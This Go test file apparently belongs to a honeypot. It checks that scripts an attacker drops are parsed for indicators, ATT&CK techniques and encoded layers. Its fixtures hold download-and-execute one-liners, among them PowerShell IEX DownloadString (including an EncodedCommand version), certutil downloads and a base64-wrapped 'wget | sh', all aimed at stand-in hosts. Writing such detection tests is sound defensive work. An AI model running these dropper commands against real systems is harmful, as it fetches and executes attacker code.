package core

import (
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"maps"
	"slices"
	"strings"
	"testing"

	"labrea/internal/shell"
)

// scriptServer is a server with a feed store, its telemetry in the buffer, and an adversary.
func scriptServer(t *testing.T) (*Server, *Adversary, *bytes.Buffer) {
	t.Helper()
	s := feedServer(t, "")
	var log bytes.Buffer
	s.Tel = NewTelemetry(&log)
	a, _ := s.T.Resolve(nil, "fp|192.0.2.61")
	return s, a, &log
}

// scriptEnc is s as PowerShell's -EncodedCommand carries it: the base64 of its UTF-16LE (s is ASCII).
func scriptEnc(s string) string {
	b := make([]byte, 0, 2*len(s))
	for i := range len(s) {
		b = append(b, s[i], 0)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func scriptSum(s string) string {
	h := sha256.Sum256([]byte(s))
	return hex.EncodeToString(h[:])
}

// scriptStrs is a JSON event's list of strings.
func scriptStrs(v any) []string {
	l, _ := v.([]any)
	out := make([]string, 0, len(l))
	for _, x := range l {
		out = append(out, fmt.Sprint(x))
	}
	return out
}

// A PowerShell script written on a host gives the URLs, host names and addresses of its text and of
// its -EncodedCommand layer as a dropped payload's IOCs, noted with the script's SHA-256, the
// techniques of its type and text, and one script_drop event.
func TestScriptDropIOCs(t *testing.T) {
	s, a, log := scriptServer(t)
	text := "$u = 'http://203.0.113.10:8080/stage2.exe'\r\n(New-Object Net.WebClient).DownloadFile($u, \"$env:TEMP\\s.exe\")\r\n" +
		"powershell -nop -w hidden -EncodedCommand " + scriptEnc("IEX (New-Object Net.WebClient).DownloadString('https://cdn.example.com/a.ps1')") + "\r\n"
	p := `C:\Windows\Temp\dl.ps1`
	s.payloads(a, "bwp-fs01", "windows", map[string]shell.Change{p: {Data: text}}, nil)
	evs := eventsNamed(log, "script_drop")
	if len(evs) != 1 {
		t.Fatalf("script_drop: %v", evs)
	}
	ev, sum := evs[0], scriptSum(text)
	if ev["path"] != p || ev["host"] != "bwp-fs01" || ev["sha256"] != sum || ev["script"] != ".ps1" || ev["layers"] != 1.0 ||
		ev["size"] != float64(len(text)) || ev["truncated"] != nil {
		t.Fatalf("script_drop: %v", ev)
	}
	for f, want := range map[string][]string{"urls": {"http://203.0.113.10:8080/stage2.exe", "https://cdn.example.com/a.ps1"},
		"hosts": {"cdn.example.com"}, "ips": {"203.0.113.10:8080"}, "attack": {"T1059.001", "T1105"}} {
		if got := scriptStrs(ev[f]); !slices.Equal(got, want) {
			t.Errorf("%s: %q, want %q", f, got, want)
		}
	}
	c := s.T.IOC
	for _, k := range []string{"url\x00http://203.0.113.10:8080/", "url\x00http://203.0.113.10:8080/stage2.exe", "addr\x00203.0.113.10:8080",
		"url\x00https://cdn.example.com/", "url\x00https://cdn.example.com/a.ps1", "domain\x00cdn.example.com"} {
		if o := c.obs[k]; o == nil || o.Note != sum || !slices.Equal(o.Services, []string{"payload"}) {
			t.Errorf("%q: %+v", k, o)
		}
	}
	if c.obs["file\x00"+sum] != nil {
		t.Error("a script's hash is a file indicator")
	}
	attack := eventsNamed(log, "attack")
	if !slices.ContainsFunc(attack, func(e map[string]any) bool {
		return e["technique"] == "T1059.001" && e["trigger"] == "script.drop" && e["service"] == "payload"
	}) {
		t.Errorf("attack: %v", attack)
	}
	dec := eventsNamed(log, "payload_decoded")
	if len(dec) != 1 || dec[0]["api"] != "script" || !strings.Contains(fmt.Sprint(dec[0]["layers"]), "DownloadString") {
		t.Errorf("payload_decoded: %v", dec)
	}
}

// Each script type gives its interpreter's technique, and its text the techniques it shows: a
// download through a COM object in VBScript or JScript, a command a batch file runs.
func TestScriptDropTechniques(t *testing.T) {
	s, a, log := scriptServer(t)
	for _, tc := range []struct {
		path, text string
		want       []string
	}{
		{`C:\Users\Public\a.vbs`, "Set x = CreateObject(\"MSXML2.XMLHTTP\")\r\nx.Open \"GET\", \"http://198.51.100.5/p.txt\", False\r\n", []string{"T1059.005", "T1105"}},
		{`C:\Users\Public\a.js`, "var h = new ActiveXObject(\"WinHttp.WinHttpRequest.5.1\"); h.Open(\"GET\", \"http://198.51.100.6/p\", false);", []string{"T1059.007", "T1105"}},
		{`C:\Users\Public\a.jse`, "#@~^AQAAAA==^#~@", []string{"T1059.007"}},
		{`C:\Users\Public\a.hta`, "<script language=\"VBScript\">CreateObject(\"WScript.Shell\").Run \"cmd /c dir\"</script>", []string{"T1218.005"}},
		{`C:\Users\Public\a.wsf`, "<job><script language=\"JScript\">WScript.Echo(\"x\")</script></job>", []string{"T1059.007"}},
		{`C:\Users\Public\a.cmd`, "@echo off\r\nwhoami /all\r\n", []string{"T1059.003", "T1033"}},
		{`C:\Users\Public\UP.PS1`, "Get-Process\r\n", []string{"T1059.001"}},
		{`C:\Users\Public\m.psm1`, "function Get-X { 1 }\r\n", []string{"T1059.001"}},
		{`C:\Users\Public\a.txt`, "http://198.51.100.7/not-a-script\r\n", nil},
	} {
		log.Reset()
		s.payloads(a, "bwp-fs01", "windows", map[string]shell.Change{tc.path: {Data: tc.text}}, nil)
		evs := eventsNamed(log, "script_drop")
		if tc.want == nil {
			if len(evs) != 0 {
				t.Errorf("%s: %v", tc.path, evs)
			}
			continue
		}
		if len(evs) != 1 || !slices.Equal(scriptStrs(evs[0]["attack"]), tc.want) {
			t.Errorf("%s: %v, want %q", tc.path, evs, tc.want)
		}
	}
}

// Not read: binary bytes, a program with a script's name, a removed file, a folder, and a copy of a
// file the host holds (the world's own); an edited copy is the attacker's.
func TestScriptDropSkips(t *testing.T) {
	s, a, log := scriptServer(t)
	v := s.winHostView(a, "bwp-fs01")
	world := ""
	for _, p := range slices.Sorted(maps.Keys(v.Files)) {
		if d := v.Files[p]; d != "" && !strings.Contains(d, "\x00") {
			world = d
			break
		}
	}
	if world == "" {
		t.Fatal("bwp-fs01 holds no text file")
	}
	s.payloads(a, "bwp-fs01", "windows", map[string]shell.Change{
		`C:\Windows\Temp\bin.ps1`:  {Data: "IEX 'http://198.51.100.8/a'\x00\x01"},
		`C:\Windows\Temp\elf.ps1`:  {Data: "\x7fELF http://198.51.100.8/b", Exe: &shell.Exe{Kind: "elf"}},
		`C:\Windows\Temp\gone.ps1`: {Gone: true},
		`C:\Windows\Temp\dir.ps1`:  {Dir: true},
		`C:\Windows\Temp\copy.bat`: {Data: world},
	}, nil)
	if evs := eventsNamed(log, "script_drop"); len(evs) != 0 {
		t.Fatalf("read: %v", evs)
	}
	s.payloads(a, "bwp-fs01", "windows", map[string]shell.Change{`C:\Windows\Temp\edit.bat`: {Data: world + "\r\nrem x\r\n"}}, nil)
	if evs := eventsNamed(log, "script_drop"); len(evs) != 1 || evs[0]["path"] != `C:\Windows\Temp\edit.bat` {
		t.Fatalf("edited copy: %v", evs)
	}
}

// A copy of a file the session wrote and that was not read (a.txt) is read where it lands as a
// script; a copy of an earlier script drop is not read again.
func TestScriptDropCopyOfOwnFile(t *testing.T) {
	s, a, log := scriptServer(t)
	text := "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')\r\n"
	write := func(p string) {
		ch := map[string]shell.Change{p: {Data: text}}
		s.ov(a).PutFiles("bwp-fs01", ch) // as a run keeps its files before payloads reads them
		s.payloads(a, "bwp-fs01", "windows", ch, nil)
	}
	write(`C:\Windows\Temp\a.txt`)
	write(`C:\Windows\Temp\a.ps1`)
	evs := eventsNamed(log, "script_drop")
	if len(evs) != 1 || evs[0]["path"] != `C:\Windows\Temp\a.ps1` || !slices.Equal(scriptStrs(evs[0]["urls"]), []string{"http://198.51.100.7/a.ps1"}) {
		t.Fatalf("script_drop: %v", evs)
	}
	if o := s.T.IOC.obs["url\x00http://198.51.100.7/a.ps1"]; o == nil {
		t.Error("no URL indicator")
	}
	write(`C:\Windows\Temp\b.ps1`)
	if evs := eventsNamed(log, "script_drop"); len(evs) != 1 {
		t.Fatalf("a copy of an earlier drop was read again: %v", evs)
	}
}

// The work is bounded: a script's text is read to its first 256 KiB (cut back to a delimiter), its
// layers to 256 KiB, 16 indicators of a kind and 16 scripts of one call.
func TestScriptDropBounds(t *testing.T) {
	s, a, log := scriptServer(t)
	long := "certutil -urlcache -f http://198.51.100.20/a.exe a.exe\r\n" + strings.Repeat("rem padding line\r\n", scriptScanMax/18+1) +
		"certutil -urlcache -f http://198.51.100.21/late.exe late.exe\r\n"
	s.payloads(a, "bwp-fs01", "windows", map[string]shell.Change{`C:\Windows\Temp\long.bat`: {Data: long}}, nil)
	evs := eventsNamed(log, "script_drop")
	if len(evs) != 1 || evs[0]["truncated"] != true || evs[0]["size"] != float64(len(long)) ||
		!slices.Equal(scriptStrs(evs[0]["urls"]), []string{"http://198.51.100.20/a.exe"}) {
		t.Fatalf("long: %v", evs)
	}
	if s.T.IOC.obs["url\x00http://198.51.100.21/"] != nil || s.T.IOC.obs["url\x00http://198.51.100.20/"] == nil {
		t.Error("long: the cut")
	}

	var many strings.Builder
	for i := range 40 {
		fmt.Fprintf(&many, "Invoke-WebRequest http://198.51.100.%d/x -OutFile x%d\r\n", i+1, i)
	}
	log.Reset()
	s.payloads(a, "bwp-fs01", "windows", map[string]shell.Change{`C:\Windows\Temp\many.ps1`: {Data: many.String()}}, nil)
	evs = eventsNamed(log, "script_drop")
	sum, urls := scriptSum(many.String()), 0
	for _, o := range s.T.IOC.obs {
		if o.Kind == "url" && o.Note == sum {
			urls++
		}
	}
	if len(evs) != 1 || len(scriptStrs(evs[0]["urls"])) != 16 || urls != 32 {
		t.Fatalf("many: %d urls recorded, %v", urls, evs)
	}

	ch := map[string]shell.Change{}
	for i := range 20 {
		ch[fmt.Sprintf(`C:\Windows\Temp\s%02d.bat`, i)] = shell.Change{Data: fmt.Sprintf("echo %d\r\n", i)}
	}
	log.Reset()
	s.payloads(a, "bwp-fs01", "windows", ch, nil)
	if evs := eventsNamed(log, "script_drop"); len(evs) != scriptFilesMax || evs[0]["path"] != `C:\Windows\Temp\s00.bat` {
		t.Fatalf("files: %d", len(evs))
	}

	big := strings.Repeat("x", 64<<10)
	if got := scriptLayers([]string{big, big, big, big, big}); len(got) != 4 {
		t.Errorf("layers: %d", len(got))
	}
	text, cut := scriptText(strings.Repeat("a", scriptScanMax-3) + " http://198.51.100.9/x")
	if !cut || len(text) != scriptScanMax-2 || strings.Contains(text, "http") {
		t.Errorf("text: %d %v", len(text), cut)
	}
}

// A #! script's own text is payload_drop's: script_drop reads only the layers encoded in it.
func TestScriptDropShebang(t *testing.T) {
	s, a, log := scriptServer(t)
	text := "#!/bin/sh\necho " + base64.StdEncoding.EncodeToString([]byte("wget -q -O- http://198.51.100.30/x.sh | sh")) + " | base64 -d | sh\n"
	plain := "#!/bin/sh\nwget -q http://198.51.100.31/y.sh\n"
	s.payloads(a, "bwp-db01", "linux", map[string]shell.Change{
		"/tmp/x.sh": {Data: text, Exe: &shell.Exe{Kind: "script"}},
		"/tmp/y.sh": {Data: plain, Exe: &shell.Exe{Kind: "script"}},
		"/tmp/z.sh": {Data: plain + "# no #! drop\n"},
	}, nil)
	evs := eventsNamed(log, "script_drop")
	if len(evs) != 1 || evs[0]["path"] != "/tmp/x.sh" || evs[0]["script"] != "#!" || evs[0]["layers"] != 1.0 ||
		!slices.Equal(scriptStrs(evs[0]["urls"]), []string{"http://198.51.100.30/x.sh"}) || evs[0]["attack"] != nil {
		t.Fatalf("script_drop: %v", evs)
	}
	if o := s.T.IOC.obs["url\x00http://198.51.100.30/x.sh"]; o == nil || o.Note != scriptSum(text) {
		t.Errorf("layer IOC: %+v", o)
	}
	if len(eventsNamed(log, "payload_drop")) != 2 {
		t.Errorf("payload_drop: %v", eventsNamed(log, "payload_drop"))
	}
}

// A script that a shell command writes is read as it lands: here a batch file echoed on a Windows
// host over a SYSTEM command line.
func TestScriptDropFromShell(t *testing.T) {
	s, a, log := scriptServer(t)
	s.NoDelay = true
	s.sysExec(a, "bwp-fs01", `echo certutil -urlcache -f http://203.0.113.5:8080/s.exe C:\Windows\Temp\s.exe > C:\Windows\Temp\get.bat`, "", "", nil)
	evs := eventsNamed(log, "script_drop")
	if len(evs) != 1 || !strings.EqualFold(fmt.Sprint(evs[0]["path"]), `C:\Windows\Temp\get.bat`) ||
		!slices.Equal(scriptStrs(evs[0]["attack"]), []string{"T1059.003", "T1105"}) {
		t.Fatalf("script_drop: %v\n%s", evs, log)
	}
	if o := s.T.IOC.obs["addr\x00203.0.113.5:8080"]; o == nil || o.Note != evs[0]["sha256"] {
		t.Errorf("addr: %+v", o)
	}
}
